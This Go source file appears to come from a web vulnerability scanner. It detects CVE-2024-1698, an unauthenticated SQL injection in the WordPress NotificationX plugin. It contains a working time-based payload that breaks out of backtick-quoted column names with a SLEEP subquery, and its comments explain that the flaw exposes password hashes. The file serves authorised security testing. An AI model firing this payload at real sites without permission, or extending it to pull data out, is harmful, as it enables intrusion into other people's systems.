package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(WordPressNotificationX{}) }

const ruleNotificationX = "app.wordpress.cve-2024-1698"

// notificationXSleep is the type that closes the column's backticks in
// NotificationX's UPDATE `stats` SET `<type>` = `<type>` + 1 WHERE ...,
// twice, and leaves it valid with its WHERE: the column set to itself plus
// a subquery that sleeps, then to itself again.
func notificationXSleep(secs int) string {
	return fmt.Sprintf("clicks`=`clicks`+(SELECT 0 FROM (SELECT SLEEP(%d))x),`clicks`=`clicks", secs)
}

// WordPressNotificationX checks the NotificationX plugin for CVE-2024-1698
// (through 2.8.2): its analytics route, open to anyone, puts the type it's
// given into an UPDATE as a column's name, unescaped, so anyone runs SQL
// (reading the users table's password hashes).
//
// Where the REST index lists /notificationx/v1/analytics, it posts a type
// that closes the name's backticks and adds a subquery that sleeps, timed
// (inject.ConfirmDelay: a control, the delay doubled), after a plain click
// (today's row, which the UPDATE must match). The generic SQL
// injection check doesn't send it: the value is in an UPDATE before its
// WHERE, and its payloads that end the statement with a comment would
// drop the WHERE. This one keeps it: the statement updates the row a
// click on the notification would (its count, set to itself), and nothing
// else. --level intrusive.
type WordPressNotificationX struct{}

func (WordPressNotificationX) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.wordpress-notificationx",
		Name: "WordPress NotificationX SQL injection (CVE-2024-1698)",
		Description: "On WordPress with NotificationX, posts its analytics route a type that closes the column's " +
			"backticks and sleeps, timed with a control and the delay doubled: SQL anyone runs. The UPDATE keeps its " +
			"WHERE; the row it touches is the one a click would.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Intrusive,
		Tags:          []string{"apps", "wordpress", "php", "sqli"},
		Rules:         []string{ruleNotificationX},
	}
}

func (WordPressNotificationX) Run(ctx context.Context, env *engine.Env) error {
	for _, base := range wordpressBases(env) {
		if err := ctx.Err(); err != nil {
			return err
		}
		index, err := env.HTTP.Get(ctx, base.ResolveReference(&url.URL{Path: "wp-json/notificationx/v1"}).String())
		if err != nil || index.Response.StatusCode != http.StatusOK || !strings.Contains(string(index.Body), `notificationx\/v1\/analytics"`) {
			continue
		}
		route := base.ResolveReference(&url.URL{Path: "wp-json/notificationx/v1/analytics"}).String()
		// A click first, as a visitor's: it adds today's row for the
		// notification, which the UPDATE needs to match (and sleep on).
		if b, err := json.Marshal(map[string]string{"nx_id": "1", "type": "clicks"}); err == nil {
			if req, err := http.NewRequestWithContext(ctx, http.MethodPost, route, bytes.NewReader(b)); err == nil {
				req.Header.Set("Content-Type", "application/json")
				_, _ = env.HTTP.Do(req)
			}
		}
		var last *httpx.Exchange
		res, ok, err := inject.ConfirmDelay(ctx, env.Settings.TimeDelay, func(ctx context.Context, secs int) (time.Duration, error) {
			t := "clicks"
			if secs > 0 {
				t = notificationXSleep(secs)
			}
			b, _ := json.Marshal(map[string]string{"nx_id": "1", "type": t})
			req, err := http.NewRequestWithContext(ctx, http.MethodPost, route, bytes.NewReader(b))
			if err != nil {
				return 0, err
			}
			req.Header.Set("Content-Type", "application/json")
			ex, err := env.HTTP.Do(req)
			if err != nil {
				return 0, err
			}
			if secs > 0 && last == nil {
				last = ex
			}
			return ex.Duration, nil
		})
		if err != nil || !ok || last == nil {
			continue
		}
		ev := last.Evidence()
		ev.Payload = notificationXSleep(res.Seconds)
		ev.Data = map[string]string{"timings": fmt.Sprint(res.Observed),
			"shown": fmt.Sprintf("a type closing the column's backticks with a subquery that sleeps delayed the "+
				"analytics route as asked (%v, with controls and the delay doubled)", res.Observed)}
		env.Emit(finding.Finding{RuleID: ruleNotificationX, Confidence: finding.ConfidenceFirm,
			Location: finding.Location{URL: route, Method: http.MethodPost, Parameter: "type", ParameterIn: "body"}, Evidence: ev})
		return nil
	}
	return nil
}
